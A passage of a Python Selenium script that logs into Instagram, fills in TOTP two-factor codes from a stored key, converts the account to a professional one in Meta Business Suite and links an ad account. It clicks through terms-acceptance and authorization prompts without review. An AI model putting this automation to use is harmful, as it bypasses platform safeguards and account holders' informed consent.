                                    break
                        except Exception:
                            continue
                    
                    if visible_choices and not choice_submitted:
                        print("\n[2FA METHOD SELECTION DETECTED]")
                        print("Auto-selecting first available verification method:")
                        for index, (name, _) in enumerate(visible_choices):
                            print(f"  {index + 1}: {name}")
                        
                        try:
                            sel_index = 0
                            try:
                                visible_choices[sel_index][1].click()
                            except Exception:
                                driver.execute_script("arguments[0].click();", visible_choices[sel_index][1])
                            print(f"Selected: {visible_choices[sel_index][0]}")
                            time.sleep(2)
                            
                            # Find Next/Send Code button and click it
                            next_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'Next') or contains(text(), 'Send') or contains(text(), 'Continue')]")
                            if next_btns:
                                try:
                                    next_btns[0].click()
                                except Exception:
                                    driver.execute_script("arguments[0].click();", next_btns[0])
                                print("Clicked Next/Send button.")
                            else:
                                try:
                                    btn = driver.find_element(By.CSS_SELECTOR, "button[type='submit']")
                                    try:
                                        btn.click()
                                    except:
                                        driver.execute_script("arguments[0].click();", btn)
                                except:
                                    pass
                            choice_submitted = True
                            choice_submitted_time = time.time()
                        except Exception as e:
                            print(f"Failed selection process: {e}")
                        time.sleep(5)
                        continue
                        
                    # 2. Check if 2FA input is present
                    two_factor_inputs = []
                    possible_selectors = [
                        (By.NAME, "verificationCode"),
                        (By.XPATH, "//input[@type='text' and @id='_r_f_']"),
                        (By.XPATH, "//input[@type='text' and contains(@id, 'r_f')]"),
                        (By.XPATH, "//input[contains(@placeholder, 'Code') or contains(@aria-label, 'Code')]")
                    ]
                    
                    for by_type, selector in possible_selectors:
                        try:
                            elems = driver.find_elements(by_type, selector)
                            if elems:
                                displayed_elems = [el for el in elems if el.is_displayed()]
                                if displayed_elems:
                                    two_factor_inputs = displayed_elems
                                    break
                        except Exception:
                            continue

                        # Fallback: if no selector matches but a single text input is displayed on the 2FA page
                        if not two_factor_inputs:
                            try:
                                text_inputs = driver.find_elements(By.XPATH, "//input[@type='text']")
                                displayed_text_inputs = [el for el in text_inputs if el.is_displayed()]
                                if len(displayed_text_inputs) == 1:
                                    # Ensure we are actually on a verification/code page
                                    body_text = ""
                                    try:
                                        body_text = driver.find_element(By.TAG_NAME, "body").text.lower()
                                    except:
                                        pass
                                    if any(word in body_text for word in ["code", "verification", "two-factor", "authenticator"]):
                                        two_factor_inputs = displayed_text_inputs
                            except Exception:
                                pass

                    if two_factor_inputs:
                        print("\n[2FA DETECTED] Instagram is asking for a security/verification code.")
                        verification_code = ""
                        if two_factor_key:
                            verification_code = get_totp_code(two_factor_key)
                            if verification_code:
                                print(f"Automatically generated 2FA code: {verification_code}")
                        if not verification_code:
                            print("2FA key not available. Leaving field blank.")
                        if verification_code:
                            target_input = two_factor_inputs[0]
                            try:
                                # Use React prototype value setter to bypass Virtual DOM state locking
                                react_setter_js = """
                                var val = arguments[1];
                                var el = arguments[0];
                                var nativeInputValueSetter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value").set;
                                nativeInputValueSetter.call(el, val);
                                el.dispatchEvent(new Event('input', { bubbles: true }));
                                el.dispatchEvent(new Event('change', { bubbles: true }));
                                """
                                driver.execute_script(react_setter_js, target_input, verification_code)
                                print("Entered 2FA code instantly via React JS setter.")
                            except Exception as js_err:
                                print(f"React JS setter failed: {js_err}. Trying standard input...")
                                try:
                                    target_input.clear()
                                    target_input.send_keys(verification_code)
                                except Exception as send_err:
                                    print(f"Failed to enter code: {send_err}")
                            
                            # Look for Confirm/Submit buttons case-insensitively
                            confirm_btn_selectors = [
                                "//button[contains(translate(., 'CONFIRM', 'confirm'), 'confirm')]",
                                "//button[contains(translate(., 'SUBMIT', 'submit'), 'submit')]",
                                "//button[contains(translate(., 'CONTINUE', 'continue'), 'continue')]",
                                "//*[@role='button' and contains(translate(., 'CONFIRM', 'confirm'), 'confirm')]",
                                "button[type='submit']",
                                "button[type='button']"
                            ]
                            
                            clicked = False
                            for selector in confirm_btn_selectors:
                                try:
                                    if selector.startswith("//"):
                                        elems = driver.find_elements(By.XPATH, selector)
                                    else:
                                        elems = driver.find_elements(By.CSS_SELECTOR, selector)
                                    if elems:
                                        displayed_elems = [el for el in elems if el.is_displayed()]
                                        btn = displayed_elems[0] if displayed_elems else elems[0]
                                        try:
                                            btn.click()
                                        except Exception:
                                            driver.execute_script("arguments[0].click();", btn)
                                        clicked = True
                                        print(f"Clicked 2FA confirm button: '{btn.text}'")
                                        break
                                except Exception:
                                    continue
                            
                            if not clicked:
                                print("Could not click confirm button automatically. Attempting submission on verification field...")
                                try:
                                    target_input.submit()
                                except:
                                    pass
                        
                        # Give it a moment to process the 2FA code
                        time.sleep(5)
                    else:
                        if choice_submitted and not html_printed and choice_submitted_time and (time.time() - choice_submitted_time > 10):
                            print("\n[DEBUG] 10 seconds elapsed since 2FA method submission, but verificationCode input not found.")
                            print(f"[DEBUG] Current URL: {driver.current_url}")
                            print(f"[DEBUG] Page Title: {driver.title}")
                            
                            # 1. Print page text content
                            try:
                                body_text = driver.find_element(By.TAG_NAME, "body").text
                                print(f"\n=== PAGE BODY TEXT SNIPPET ===\n{body_text[:1500]}\n==============================\n")
                            except Exception as text_err:
                                print(f"Failed to retrieve body text: {text_err}")
                                
                            # 2. Print all input fields
                            try:
                                all_inputs = driver.find_elements(By.TAG_NAME, "input")
                                print(f"\n[DEBUG Inputs] Found {len(all_inputs)} inputs on the page:")
                                for idx, inp in enumerate(all_inputs):
                                    print(f"  Input {idx}: name='{inp.get_attribute('name')}', type='{inp.get_attribute('type')}', placeholder='{inp.get_attribute('placeholder')}', aria-label='{inp.get_attribute('aria-label')}', id='{inp.get_attribute('id')}', displayed={inp.is_displayed()}")
                            except Exception as inp_err:
                                print(f"Failed to list inputs: {inp_err}")

                            # 3. Print all buttons
                            try:
                                all_buttons = driver.find_elements(By.TAG_NAME, "button")
                                print(f"\n[DEBUG Buttons] Found {len(all_buttons)} buttons on the page:")
                                for idx, btn in enumerate(all_buttons):
                                    print(f"  Button {idx}: text='{btn.text}', type='{btn.get_attribute('type')}', id='{btn.get_attribute('id')}', displayed={btn.is_displayed()}")
                            except Exception as btn_err:
                                print(f"Failed to list buttons: {btn_err}")

                            # 4. Print all iframes
                            try:
                                all_iframes = driver.find_elements(By.TAG_NAME, "iframe")
                                print(f"\n[DEBUG Iframes] Found {len(all_iframes)} iframes on the page:")
                                for idx, iframe in enumerate(all_iframes):
                                    print(f"  Iframe {idx}: src='{iframe.get_attribute('src')}', id='{iframe.get_attribute('id')}', name='{iframe.get_attribute('name')}'")
                            except Exception as iframe_err:
                                print(f"Failed to list iframes: {iframe_err}")

                            # 5. Save HTML source to a file (without printing it all to terminal)
                            try:
                                page_source = driver.page_source
                                with open("instagram_2fa_debug.html", "w", encoding="utf-8") as f:
                                    f.write(page_source)
                                print("\nSaved full page HTML code to: instagram_2fa_debug.html")
                            except Exception as html_err:
                                print(f"Failed to save page HTML to file: {html_err}")
                                
                            html_printed = True
                        
                    # 3. Check if successfully logged in
                    current_url = driver.current_url.lower()
                    
                    # Check for security challenge / checkpoint / account center security pages / codeentry / auth_platform
                    is_checkpoint = any(kw in current_url for kw in ["challenge", "checkpoint", "accountscenter", "codeentry", "auth_platform"])
                    if is_checkpoint:
                        print("\n[SECURITY CHALLENGE DETECTED] Instagram requires account verification.")
                        handle_interactive_verification(driver, two_factor_key)
                        continue
                        
                    if "accounts/onetap" in current_url or current_url.rstrip("/") == "https://www.instagram.com":
                        print("Instagram login detected as successful!")
                        logged_in = True
                        break
                
                if logged_in:
                    break
                else:
                    print(f"[WARNING] Login attempt {login_attempt}/2 did not succeed.")
                    if login_attempt < 2:
                        print("Refreshing page and retrying login...")
                        time.sleep(3)
                    
            if not logged_in:
                print("\nDid not complete automatic login.")
                print("Please manually log in or complete verification in the browser window.")
                print("Waiting up to 3 minutes for you to complete manual login...")
                start_manual_time = time.time()
                last_manual_screenshot = time.time()
                for index in range(90):
                    time.sleep(2)
                    if time.time() - start_manual_time > 10 and time.time() - last_manual_screenshot >= 10:
                        save_timeout_screenshot(driver, "manual_login_wait")
                        last_manual_screenshot = time.time()
                    if index % 5 == 0:
                        try:
                            print(f"[STATUS] Manual Login Wait... (URL: {driver.current_url})")
                        except:
                            pass
                    current_url = driver.current_url.lower()
                    if "accounts/onetap" in current_url or current_url.rstrip("/") == "https://www.instagram.com":
                        print("Login success detected!")
                        logged_in = True
                        break
            
            if not logged_in:
                print("Error: Login failed or timed out.")
                driver.quit()
                return False
                
        time.sleep(5) # Let session settle
        
        # Step 2: Go to Facebook Business Suite Login URL
        report_step(4, "💼 Navigating Meta Business Suite", "Opening FB Business Suite login portal")
        print("\nNavigating to Facebook Business login page...")
        driver.get(FB_LOGIN_URL)
        
        time.sleep(3)
        handle_cookies(driver)
        
        print("Looking for the 'Continue with Instagram' button...")
        time.sleep(3) # Wait for page load
        
        # Check if we were redirected to standard Facebook Login page
        current_url = driver.current_url.lower()
        if "facebook.com/login" in current_url or "facebook.com/login.php" in current_url:
            print("\n[WARNING] Redirected to Facebook Login page instead of Meta for Business login page!")
            print("This usually happens when Meta's security/bot detection triggers and redirects guest sessions.")
            print(f"Current URL: {driver.current_url}")
            
        ig_btn = None
        selectors = [
            "//button[contains(text(), 'Continue with Instagram')]",
            "//a[contains(text(), 'Continue with Instagram')]",
            "//div[contains(text(), 'Continue with Instagram')]",
            "//span[contains(text(), 'Continue with Instagram')]",
            "//*[contains(text(), 'Continue with Instagram')]"
        ]
        
        for selector in selectors:
            try:
                elements = driver.find_elements(By.XPATH, selector)
                for el in elements:
                    # Skip the footer links to instagram.com
                    href = el.get_attribute("href") or ""
                    if "instagram.com" in href and "loginpage" not in href and "continue" not in href.lower():
                        continue
                    if el.is_displayed():
                        ig_btn = el
                        break
                if ig_btn:
                    break
            except Exception:
                continue
                
        if ig_btn:
            print("Clicking 'Continue with Instagram' button...")
            try:
                ig_btn.click()
            except Exception as click_err:
                print(f"Click failed: {click_err}. Trying click via JavaScript...")
                try:
                    driver.execute_script("arguments[0].click();", ig_btn)
                except Exception as js_err:
                    print(f"JS click failed: {js_err}")
                    
            # Wait for popup and handle professional account setup/login
            main_window = driver.current_window_handle
            popup_window = None
            
            # Poll for 5 seconds to see if a popup window opens
            start_wait = time.time()
            while time.time() - start_wait < 5:
                if len(driver.window_handles) > 1:
                    for handle in driver.window_handles:
                        if handle != main_window:
                            popup_window = handle
                            driver.switch_to.window(popup_window)
                            print("Switched to Instagram authorization popup.")
                            break
                    break
                time.sleep(0.5)
                
            # Handle popup page flow (Login -> 2FA -> Professional Setup)
            popup_start_time = time.time()
            last_popup_screenshot = time.time()
            step_attempts = {}
            # Loop for up to 90 seconds to process the popup actions
            while time.time() - popup_start_time < 90:
                time.sleep(1)
                
                # Check if the popup window has closed
                if len(driver.window_handles) == 1:
                    print("Popup window closed automatically.")
                    break
                    
                # Check for timeout screenshot (>10 seconds in popup)
                if time.time() - popup_start_time > 10 and time.time() - last_popup_screenshot >= 10:
                    save_timeout_screenshot(driver, "popup_wait")
                    last_popup_screenshot = time.time()
                    
                try:
                    current_url = driver.current_url
                    if current_url:
                        current_url = current_url.lower()
                    else:
                        current_url = ""
                except:
                    print("Popup window appears to be closed or inaccessible.")
                    break
                
                # Check for security challenge / checkpoint / account center security pages / codeentry / auth_platform in popup
                is_checkpoint = any(kw in current_url for kw in ["challenge", "checkpoint", "accountscenter", "codeentry", "auth_platform"])
                if is_checkpoint:
                    print("\n[SECURITY CHALLENGE DETECTED IN POPUP] Instagram requires account verification.")
                    handle_interactive_verification(driver, two_factor_key)
                    time.sleep(5)
                    continue
                
                # Case E: Professional Account Conversion Page (using state recognition)
                is_professional_url = any(kw in current_url for kw in ["convert", "professional"])
                is_conversion_screen = False
                try:
                    # Quick check for any signature professional screen elements
                    is_conversion_screen = len(driver.find_elements(By.XPATH, 
                        "//*[contains(text(), 'Which best describes you')] | "
                        "//*[contains(text(), 'Best for public figures')] | "
                        "//*[contains(text(), 'Select a category')] | "
                        "//*[contains(text(), 'Switch to a professional')] | "
                        "//*[contains(text(), 'is ready') or contains(text(), 'account is ready')]"
                    )) > 0
                except:
                    pass
                    
                if is_professional_url or is_conversion_screen:
                    # Detect and count attempts for the current state to prevent stuck loops
                    active_state = None
                    try:
                        if driver.find_elements(By.XPATH, "//*[contains(translate(., 'READY', 'ready'), 'is ready') or contains(translate(., 'READY', 'ready'), 'account is ready')]"):
                            active_state = "State5_Ready"
                        elif driver.find_elements(By.XPATH, "//*[contains(text(), 'Switch to a professional account') or contains(text(), 'Switch to a professional')]"):
                            active_state = "State4_SwitchConfirmation"
                        elif driver.find_elements(By.XPATH, "//*[contains(text(), 'Select a category') or contains(text(), 'What category best describes you') or .//input[contains(@placeholder, 'Search')]]"):
                            active_state = "State3_CategorySelection"
                        elif driver.find_elements(By.XPATH, "//*[contains(text(), 'Which best describes you') or contains(text(), 'Which best describes')]"):
                            active_state = "State1_CreatorSelection"
                        elif driver.find_elements(By.XPATH, "//*[contains(text(), 'Best for public figures') or contains(text(), 'Flexible profile controls') or contains(text(), 'More growth tools')]"):
                            active_state = "State2_CreatorBenefits"
                    except:
                        pass
                        
                    if active_state:
                        step_attempts[active_state] = step_attempts.get(active_state, 0) + 1
                        print(f"[POPUP MONITOR] Active State: {active_state} (Attempt {step_attempts[active_state]} of 2)")
                        if step_attempts[active_state] > 2:
                            print(f"[POPUP MONITOR] State {active_state} is stuck. Closing companion window for recovery...")
                            try:
                                driver.close()
                            except:
                                pass
                            break

                    print("\n[PROFESSIONAL SETUP DETECTED] Running state-driven screen recognition...")
                    handled = handle_professional_conversion_step(driver)
                    if handled:
                        continue
                
                # Case A: Instagram Login Page (force_authentication triggered)
                if "accounts/login" in current_url:
                    print("\n[INFO] Instagram login page detected in popup. Logging in...")
                    handle_cookies(driver)
                    perform_login_inputs(driver, username, password)
                    time.sleep(5)
                    continue
                    
                # Case B: 2FA Page in popup
                if "two_step_verification" in current_url or "two_factor" in current_url:
                    # Look for code input field
                    two_factor_inputs = []
                    for by_type, selector in possible_selectors:
                        try:
                            elems = driver.find_elements(by_type, selector)
                            if elems:
                                displayed_elems = [el for el in elems if el.is_displayed()]
                                if displayed_elems:
                                    two_factor_inputs = displayed_elems
                                    break
                        except Exception:
                            continue
                    if two_factor_inputs:
                        print("\n[2FA DETECTED IN POPUP] Instagram is asking for a security/verification code.")
                        verification_code = ""
                        if two_factor_key:
                            verification_code = get_totp_code(two_factor_key)
                            if verification_code:
                                print(f"Automatically generated 2FA code: {verification_code}")
                        if not verification_code:
                            print("2FA key not available. Leaving field blank.")
                        if verification_code:
                            target_input = two_factor_inputs[0]
                            try:
                                # Use React prototype value setter to bypass Virtual DOM state locking
                                react_setter_js = """
                                var val = arguments[1];
                                var el = arguments[0];
                                var nativeInputValueSetter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value").set;
                                nativeInputValueSetter.call(el, val);
                                el.dispatchEvent(new Event('input', { bubbles: true }));
                                el.dispatchEvent(new Event('change', { bubbles: true }));
                                """
                                driver.execute_script(react_setter_js, target_input, verification_code)
                                print("Entered 2FA code instantly in popup via React JS setter.")
                            except Exception as js_err:
                                print(f"React JS popup entry failed: {js_err}. Trying standard input...")
                                try:
                                    target_input.clear()
                                    target_input.send_keys(verification_code)
                                except Exception as send_err:
                                    print(f"Failed to enter code in popup: {send_err}")
                            
                            # Click submit/confirm button case-insensitively
                            confirm_btn_selectors = [
                                "//button[contains(translate(., 'CONFIRM', 'confirm'), 'confirm')]",
                                "//button[contains(translate(., 'SUBMIT', 'submit'), 'submit')]",
                                "//button[contains(translate(., 'CONTINUE', 'continue'), 'continue')]",
                                "//*[@role='button' and contains(translate(., 'CONFIRM', 'confirm'), 'confirm')]",
                                "button[type='submit']",
                                "button[type='button']"
                            ]
                            clicked = False
                            for selector in confirm_btn_selectors:
                                try:
                                    if selector.startswith("//"):
                                        elems = driver.find_elements(By.XPATH, selector)
                                    else:
                                        elems = driver.find_elements(By.CSS_SELECTOR, selector)
                                    if elems:
                                        displayed_elems = [el for el in elems if el.is_displayed()]
                                        btn = displayed_elems[0] if displayed_elems else elems[0]
                                        try:
                                            btn.click()
                                        except Exception:
                                            driver.execute_script("arguments[0].click();", btn)
                                        clicked = True
                                        print(f"Clicked 2FA confirm button in popup: '{btn.text}'")
                                        break
                                except Exception:
                                    continue
                            if not clicked:
                                try:
                                    target_input.submit()
                                except:
                                    pass
                            time.sleep(5)
                    continue
                
                # Case C: Switch to a professional account authorization page
                login_as_btn = None
                try:
                    elems = driver.find_elements(By.XPATH, "//*[contains(text(), 'Log in as') or contains(text(), 'Switch to a professional')]")
                    for el in elems:
                        if el.is_displayed() and "Log in as" in el.text:
                            login_as_btn = el
                            break
                except:
                    pass
                    
                if login_as_btn:
                    print(f"[NON-PROFESSIONAL ACCOUNT DETECTED] Clicking '{login_as_btn.text}'...")
                    try:
                        login_as_btn.click()
                    except:
                        driver.execute_script("arguments[0].click();", login_as_btn)
                    time.sleep(3)
                    continue
                
                # Case D: General Authorization confirmation (click Allow/Authorize/Continue)
                auth_btn = None
                try:
                    auth_selectors = [
                        "//button[text()='Allow' or contains(text(), 'Allow') or contains(text(), 'Authorize') or contains(text(), 'Confirm')]",
                        "//button[contains(text(), 'Continue')]",
                        "//button[contains(text(), 'Allow') or contains(text(), 'Authorize')]"
                    ]
                    for selector in auth_selectors:
                        elems = driver.find_elements(By.XPATH, selector)
                        for el in elems:
                            if el.is_displayed():
                                text_lower = el.text.lower()
                                if not any(word in text_lower for word in ["cancel", "decline", "not now", "back"]):
                                    auth_btn = el
                                    break
                        if auth_btn:
                            break
                except:
                    pass
                    
                if auth_btn:
                    print(f"[AUTHORIZATION DETECTED] Clicking '{auth_btn.text}' button in popup...")
                    try:
                        auth_btn.click()
                    except:
                        driver.execute_script("arguments[0].click();", auth_btn)
                    time.sleep(5)
                    continue
                
                # If window handles are back to 1, popup closed itself
                if len(driver.window_handles) == 1:
                    print("Popup window closed automatically.")
                    break
                    
                time.sleep(2)
                
            # If we used a popup window, switch back to the main window
            if popup_window:
                try:
                    # Verify first if main window is still valid and focusable
                    if main_window in driver.window_handles:
                        driver.switch_to.window(main_window)
                        print("Switched back to main window.")
                        
                        # Refresh the main window backend page to load changes
                        print("Refreshing backend page...")
                        driver.refresh()
                        time.sleep(5)
                    else:
                        # If main_window got closed, switch to the first available window handle
                        if driver.window_handles:
                            driver.switch_to.window(driver.window_handles[0])
                            print("Main window handle was lost, switched to first available window.")
                            print("Refreshing backend page...")
                            driver.refresh()
                            time.sleep(5)
                except Exception as win_err:
                    print(f"Failed to switch back to main window: {win_err}")

        # Step 3: Smart Landing Page Controller (Handles Accept terms, Onboarding dialogs, Blackouts, and Dashboard navigation)
        report_step(5, "⚙️ Smart Onboarding & Dialog Controller", "Handling popups, terms, and dashboard navigation")
        print("\n=== Post-Login Landing Page Controller ===")
        controller_start = time.time()
        last_activity_time = time.time()
        onboarding_completed = False
        
        while time.time() - controller_start < 70:
            time.sleep(2)
            
            # Safeguard window handles
            try:
                if len(driver.window_handles) == 0:
                    break
                # Ensure we are focused on the active main window
                current_handles = driver.window_handles
                if driver.current_window_handle not in current_handles:
                    driver.switch_to.window(current_handles[0])
            except:
                pass
                
            try:
                current_url = driver.current_url.lower()
            except:
                continue
                
            # Direct Navigation to Boost post picker if logged in and asset_id is present in Meta Business Suite
            if "/latest/" in current_url and "asset_id=" in current_url:
                if "boosted_item_picker" in current_url:
                    print("[SMART NAVIGATION] Already on boosted post picker page.")
                    onboarding_completed = True
                    break
                try:
                    from urllib.parse import urlparse, parse_qs, unquote
                    decoded_url = unquote(driver.current_url)
                    parsed = urlparse(decoded_url)
                    params = parse_qs(parsed.query)
                    asset_id = params.get('asset_id', [None])[0]
                    business_id = params.get('business_id', [None])[0]
                    
                    if asset_id:
                        print(f"[SMART NAVIGATION] Detected asset_id={asset_id} in URL.")
                        target_url = f"https://business.facebook.com/latest/boosted_item_picker/?asset_id={asset_id}&business_id={business_id if business_id else ''}&ir_qe_exposed=1&content_filter=All&entry_point=bizweb_home_header&nav_ref=internal_nav&selected_item=boosted_instagram_media_picker"
                        print(f"[SMART NAVIGATION] Navigating directly to ad booster page: {target_url}")
                        driver.get(target_url)
                        time.sleep(6)
                        onboarding_completed = True
                        break
                except Exception as parse_err:
                    print(f"Error parsing asset_id from URL: {parse_err}")
                
            # Check for Page Blackout / Loading Hang (no visible text elements on body)
            try:
                body_elem = driver.find_element(By.TAG_NAME, "body")
                body_text = body_elem.text.strip()
                visible_inputs = len([inp for inp in driver.find_elements(By.TAG_NAME, "input") if inp.is_displayed()])
                visible_buttons = len([btn for btn in driver.find_elements(By.TAG_NAME, "button") if btn.is_displayed()])
                
                # If page body is empty/blank and no inputs or buttons are visible, it's blacked out/hanging
                if not body_text and visible_inputs == 0 and visible_buttons == 0:
                    if time.time() - last_activity_time > 10:
                        print("[SMART RECOVERY] Main page appears blank/blacked out. Refreshing...")
                        driver.refresh()
                        last_activity_time = time.time()
                        time.sleep(5)
                        continue
                else:
                    last_activity_time = time.time()
            except:
                pass

            # State E: "Create ad" Dashboard Button
            try:
                create_ad_btn = None
                selectors = [
                    "//button[contains(., 'Create ad') or contains(text(), 'Create ad')]",
                    "//*[contains(text(), 'Create ad')]",
                    "//span[contains(text(), 'Create ad')]"
                ]
                for sel in selectors:
                    elems = driver.find_elements(By.XPATH, sel)
                    for el in elems:
                        try:
                            if el.is_displayed():
                                create_ad_btn = el
                                break
                        except:
                            continue
                    if create_ad_btn:
                        break
                
                if create_ad_btn:
                    print("[STATE RECOGNIZED] On Dashboard. Clicking 'Create ad' to begin connection flow...")
                    click_success = False
                    try:
                        create_ad_btn.click()
                        click_success = True
                    except Exception as click_err:
                        print(f"Standard click failed on 'Create ad': {click_err}. Trying JS click...")
                        try:
                            driver.execute_script("arguments[0].click();", create_ad_btn)
                            click_success = True
                        except Exception as js_err:
                            print(f"JS click failed on 'Create ad': {js_err}")
                    
                    if click_success:
                        time.sleep(5)
                        onboarding_completed = True
                        break
            except Exception as e:
                print(f"Error in State E processing: {e}")

            # State C: "Continue on Meta Business Suite" Modal
            try:
                continue_mbs = None
                selectors = [
                    "//button[contains(text(), 'Continue on Meta Business Suite')]",
                    "//*[contains(text(), 'Continue on Meta Business Suite')]"
                ]
                for sel in selectors:
                    elems = driver.find_elements(By.XPATH, sel)
                    for el in elems:
                        if el.is_displayed():
                            continue_mbs = el
                            break
                    if continue_mbs:
                        break
                if continue_mbs:
                    print("[STATE RECOGNIZED] On Onboarding dialog. Clicking 'Continue on Meta Business Suite'...")
                    try:
                        continue_mbs.click()
                    except:
                        driver.execute_script("arguments[0].click();", continue_mbs)
                    time.sleep(3)
                    continue
            except:
                pass

            # State D: Instagram Message settings "Confirm" Modal
            try:
                confirm_msg = None
                selectors = [
                    "//button[text()='Confirm' or contains(text(), 'Confirm')]",
                    "//*[text()='Confirm' or contains(text(), 'Confirm')]"
                ]
                for sel in selectors:
                    elems = driver.find_elements(By.XPATH, sel)
                    for el in elems:
                        if el.is_displayed() and "confirm" in el.text.lower():
                            confirm_msg = el
                            break
                    if confirm_msg:
                        break
                if confirm_msg:
                    print("[STATE RECOGNIZED] On Onboarding dialog. Clicking 'Confirm'...")
                    try:
                        confirm_msg.click()
                    except:
                        driver.execute_script("arguments[0].click();", confirm_msg)
                    time.sleep(3)
                    continue
            except:
                pass

            # State B: Accept Terms Page
            if "collect_form" in current_url or "accept" in current_url:
                try:
                    accept_btn = None
                    selectors = [
                        "//button[contains(., 'Accept')]",
                        "//button[contains(., 'Agree')]",
                        "//*[@role='button' and contains(., 'Accept')]",
                        "button"
                    ]
                    for sel in selectors:
                        elems = driver.find_elements(By.XPATH, sel) if sel.startswith("//") else driver.find_elements(By.CSS_SELECTOR, sel)
                        for el in elems:
                            if el.is_displayed():
                                text_lower = el.text.strip().lower()
                                # Only match elements whose text is precisely 'accept', 'agree', or similar button words
                                if text_lower in ["accept", "agree", "i accept", "i agree"]:
                                    accept_btn = el
                                    break
                        if accept_btn:
                            break
                    if accept_btn:
                        print(f"[STATE RECOGNIZED] On Accept Terms page. Clicking '{accept_btn.text}' button...")
                        try:
                            accept_btn.click()
                        except:
                            driver.execute_script("arguments[0].click();", accept_btn)
                        time.sleep(4)
                        continue
                except:
                    pass

            # State A: On standard Facebook Login page / Continue with Instagram page
            try:
                ig_btns = driver.find_elements(By.XPATH, 
                    "//button[contains(text(), 'Continue with Instagram')] | "
                    "//a[contains(text(), 'Continue with Instagram')] | "
                    "//*[contains(text(), 'Continue with Instagram')]"
                )
                displayed_ig_btn = None
                for btn in ig_btns:
                    href = btn.get_attribute("href") or ""
                    if "instagram.com" in href and "loginpage" not in href and "continue" not in href.lower():
                        continue
                    if btn.is_displayed():
                        displayed_ig_btn = btn
                        break
                if displayed_ig_btn:
                    print("[STATE RECOGNIZED] On Login page. Clicking 'Continue with Instagram'...")
                    try:
                        displayed_ig_btn.click()
                    except:
                        driver.execute_script("arguments[0].click();", displayed_ig_btn)
                    time.sleep(8)
                    
                    # Refresh the page after clicking to ensure redirect is triggered and clear any blank screens
                    print("[RECOVERY] Refreshing backend page to trigger Instagram redirection...")
                    driver.refresh()
                    time.sleep(5)
                    continue
            except:
                pass

        if not onboarding_completed:
            print("[WARNING] Exited controller loop without finding 'Create ad' button. Trying to proceed anyway...")

        # Step 4: Click Continue, handle popup, and click Continue as [Name] (Run twice)
        report_step(6, "🔗 Connecting Instagram & FB Ad Account", "Finalizing Meta Ad Account link")
        for attempt in range(1, 3):
            print(f"\n--- Ad Account Connection: Attempt {attempt} of 2 ---")
            
            # Click the "Continue" button on the booster page ("Select a post to boost")
            try:
                continue_boost = None
                selectors = [
                    "//div[contains(., 'Ad account needed to boost posts')]//button[contains(text(), 'Continue')]",
                    "//div[contains(., 'boost posts')]//button[contains(text(), 'Continue')]",
                    "//button[text()='Continue' or contains(text(), 'Continue')]",
                    "//a[contains(text(), 'Continue')]",
                    "//*[text()='Continue']"
                ]
                # Wait up to 10 seconds for the booster page / Continue button to appear
                start_wait = time.time()
                while time.time() - start_wait < 10:
                    for sel in selectors:
                        elems = driver.find_elements(By.XPATH, sel)
                        for el in elems:
                            if el.is_displayed() and "continue" in el.text.lower():
                                continue_boost = el
                                break
                        if continue_boost:
                            break
                    if continue_boost:
                        break
                    time.sleep(1)
                    
                if continue_boost:
                    print(f"[Attempt {attempt}] Clicking 'Continue' on Boost/Ad screen...")
                    try:
                        continue_boost.click()
                    except:
                        driver.execute_script("arguments[0].click();", continue_boost)
                    time.sleep(5)
                else:
                    print(f"[Attempt {attempt}] Warning: 'Continue' button on Boost/Ad screen not found.")
                    # If we don't find the connect overlay button on Attempt 1, verify if picker is loaded successfully
                    if attempt == 1:
                        try:
                            body_text = driver.find_element(By.TAG_NAME, "body").text
                            boost_btn_present = len(driver.find_elements(By.XPATH, "//button[contains(., 'Boost')] | //span[contains(., 'Boost')]")) > 0
                            if boost_btn_present or "select a post to boost" in body_text.lower():
                                print("\n=== Account Connected Successfully ===")
                                print("Instagram and Ad Account connection is already active (Boost buttons visible).")
                                return True
                        except:
                            pass
            except Exception as e:
                print(f"[Attempt {attempt}] Error clicking booster Continue button: {e}")
                
            # Click "Continue" on the Connect Meta ad account modal
            try:
                continue_connect = None
                selectors = [
                    "//div[contains(., 'Connect a Meta ad account')]//button[contains(text(), 'Continue')]",
                    "//div[contains(., 'Connect a Meta ad account')]//*[contains(text(), 'Continue')]",
                    "//div[@role='dialog']//button[text()='Continue' or contains(text(), 'Continue')]",
                    "//div[contains(@class, 'dialog')]//button[text()='Continue' or contains(text(), 'Continue')]",
                    "//button[text()='Continue' or contains(text(), 'Continue')]"
                ]
                # Wait for modal to pop up
                time.sleep(4)
                for sel in selectors:
                    elems = driver.find_elements(By.XPATH, sel)
                    for el in elems:
                        if el.is_displayed():
                            continue_connect = el
                            break
                    if continue_connect:
                        break
                if continue_connect:
                    print(f"[Attempt {attempt}] Clicking 'Continue' on Connect Meta ad account modal...")
                    try:
                        continue_connect.click()
                    except:
                        driver.execute_script("arguments[0].click();", continue_connect)
                    time.sleep(8)
                else:
                    print(f"[Attempt {attempt}] Warning: 'Continue' button on Connect Meta ad account modal not found.")
            except Exception as e:
                print(f"[Attempt {attempt}] Error clicking connect modal Continue button: {e}")

            # Check for and handle the "Continue as [Name]" button inside the popup/tab
            try:
                # Ensure the main window exists and is valid before switching
                main_window_exists = False
                try:
                    main_window_exists = main_window in driver.window_handles
                except:
                    pass
                
                if not main_window_exists:
                    if driver.window_handles:
                        main_window = driver.window_handles[0]
                        driver.switch_to.window(main_window)
                    else:
                        print(f"[Attempt {attempt}] No active window handles left! Aborting attempt.")
                        continue

                popup_window = None
                # Check for new window handle
                start_wait = time.time()
                while time.time() - start_wait < 10:
                    try:
                        current_handles = driver.window_handles
                        if len(current_handles) > 1:
                            for handle in current_handles:
                                if handle != main_window:
                                    popup_window = handle
                                    driver.switch_to.window(popup_window)
                                    print(f"[Attempt {attempt}] Switched to Login with Facebook popup/tab.")
                                    break
                            break
                    except Exception as handle_err:
                        print(f"Error checking window handles: {handle_err}")
                    time.sleep(0.5)
                            
                if popup_window:
                    time.sleep(5) # Wait for page to load
                    
                    # Verify window is still open
                    window_still_open = False
                    try:
                        if popup_window in driver.window_handles:
                            window_still_open = True
                    except:
                        pass
                        
                    if window_still_open:
                        continue_as_btn = None
                        selectors = [
                            "//button[contains(text(), 'Continue as')]",
                            "//*[contains(text(), 'Continue as')]",
                            "//div[contains(text(), 'Continue as')]"
                        ]
                        for sel in selectors:
                            try:
                                elems = driver.find_elements(By.XPATH, sel)
                                for el in elems:
                                    if el.is_displayed():
                                        continue_as_btn = el
                                        break
